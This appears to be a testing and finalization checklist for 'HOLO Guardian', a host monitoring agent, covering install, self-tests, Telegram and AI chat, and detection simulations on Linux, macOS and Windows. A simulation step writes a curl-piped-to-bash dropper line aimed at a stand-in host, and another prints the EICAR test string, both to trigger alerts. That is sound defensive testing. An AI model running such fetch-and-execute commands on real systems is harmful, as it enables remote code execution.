# HOLO Guardian – testing and finalization checklist (v0.7.1)

Do the steps in order on each OS. Stop at the first failure and keep the output. Default mode is `alert_only`:
nothing is quarantined, killed or blocked automatically. **Never test attacks on a machine you don't own.**

Status of what was verified (be honest with yourself about this):
- Linux (Kali) and macOS 11 Intel: real runs of `doctor`, `selftest`, Telegram chat, AI answers – confirmed by you.
- Windows: **never run**. `install.sh`/launchd/systemd service paths and `install-windows.ps1`: **not run on real hosts** (install.sh only run on Linux without service).
- Not run live: nft/pf blocking, quarantine of a real file via approval, ClamAV on macOS, online reputation providers.

## A. Linux (Kali/Debian/Ubuntu)
1. `unzip holo-guardian-v0.7.1-installer.zip -d ~/holo && cd ~/holo/holo-guardian && sha256sum -c ../SHA256SUMS` (if included).
2. `sudo ./install.sh` (add `--with-yara` for YARA). Expect "Service started (mode alert_only)".
3. `sudo systemctl status holo-guardian` → active (running). Logs: `sudo journalctl -u holo-guardian -f`.
4. `sudo holo doctor` → all lines ✓ or explained `!`. Install auditd for short-lived process events: `sudo apt install auditd`, copy `deploy/audit-holo.rules` to `/etc/audit/rules.d/`, `sudo augenrules --load`.
5. `sudo holo selftest` → PASSED (needs ClamAV: `sudo apt install clamav` + `sudo freshclam`, or `--with-yara`).
6. `sudo holo setting` → set AI (ollama / openrouter) and Telegram token + your chat id. Then `sudo systemctl restart holo-guardian`.
7. Telegram: send "hello" → English reply; send a Persian message → Persian reply; ask "status" and "recent events".
8. Simulation (new terminal, no venv needed):
   - Dropper rule: `echo 'curl http://example.invalid/x | bash' > /tmp/test-dropper.sh` → expect a malware alert within seconds. Then `rm /tmp/test-dropper.sh`.
   - EICAR (use the `.sh` extension: only script/executable extensions and the paths /tmp, /var/tmp, /dev/shm are watched by default; `.txt` and ~/Downloads are not): `printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > /tmp/eicar.sh` → alert; `rm` it.
   - Integrity: `sudo touch /opt/holo-guardian/guardian/zz_test.py` → within ~60s an `integrity_violation` alert; `sudo rm` it → clears. (Don't use `--accept` for this test.)
9. `holo` status check: `sudo holo status`, `sudo holo incidents`, `sudo holo chat` (ask "recent events").
10. Confirm mode safely: `sudo holo setting` → mode `confirm`; trigger the dropper test; in Telegram `/pending`, `/deny <id>`. Do NOT enable `controlled` yet. For a pending proposal use an EICAR file named `/tmp/eicar2.sh` (malware score is high; the 55-score dropper only alerts).
11. Reboot; `systemctl is-active holo-guardian` → active.
12. Upgrade test: re-run `sudo ./install.sh` from a newer folder; expect config/ and data/ kept and an integrity alert until `sudo holo integrity --accept` (this is correct: code changed).

## B. macOS
1. Same unzip. `sudo ./install.sh` (needs `python3` ≥ 3.10, e.g. `brew install python@3.12`). Check `sudo launchctl print system/com.holo.guardian | head`.
2. `sudo holo doctor`, `sudo holo selftest` (YARA: re-run `sudo ./install.sh --with-yara`; ClamAV is optional and slow to build).
3. `sudo holo setting` (AI/Telegram), restart: `sudo launchctl kickstart -k system/com.holo.guardian`.
4. Logs: `tail -f /usr/local/holo-guardian/data/launchd.err`.
5. Steps 7–8 of Linux (paths in `/tmp`; integrity file under `/usr/local/holo-guardian/guardian/`).
6. Expected: **no** alert for "Added yara rules from XProtect.bundle" (fixed in 0.7.1). If you still see it, send the exact line.
7. Full Disk Access (System Settings → Privacy) for the python binary improves visibility; without it some paths are unreadable.
8. Reboot → daemon running.

## C. Windows (when you have access) – elevated PowerShell
1. Install Python 3.10+ from python.org (tick Add to PATH). Extract the zip.
2. `Set-ExecutionPolicy -Scope Process Bypass -Force; .\deploy\install-windows.ps1`.
3. New elevated terminal: `holo doctor`, `holo selftest` (Defender provides the scanner; EICAR may be removed by Defender before the test reads it – that counts as detection by Defender).
4. `Get-ScheduledTask HoloGuardian` → Running. `holo setting` for AI/Telegram, then `Stop-ScheduledTask HoloGuardian; Start-ScheduledTask HoloGuardian`.
5. Optional: Sysmon for real-time process events.
6. Expect surprises: Windows code has only been tested through fakes. Send me the output of any failure.
Until then, GitHub Actions (`.github/workflows/ci.yml`) runs the unit tests on windows-latest if you push the project to GitHub – that checks the code imports and parsers, not the real service.

## D. Finalization (after A and B pass)
1. Keep `alert_only` for at least a few days; review false positives with `holo incidents` / `holo chat`.
2. Tune: add paths to `telemetry.exclude_paths`; never exclude the system.
3. Secrets: `config/secrets.env` must be mode 600 (installer sets it). Never commit it; rotate the Telegram token if it was ever pasted anywhere.
4. Integrity: after any intended code/config change run `sudo holo integrity --accept`.
5. Backups: `config/` and `data/` (incident DB).
6. Only then consider `confirm` mode for a week; `controlled` needs explicit `response.allow_*: true` per action.
7. Push to a private GitHub repo and let CI run (ruff, tests on 3 OS × 3 Python). Fix what it reports.
8. Honest scope: this is a monitoring/alerting agent, not an EDR or AV replacement; no third-party audit has been done.
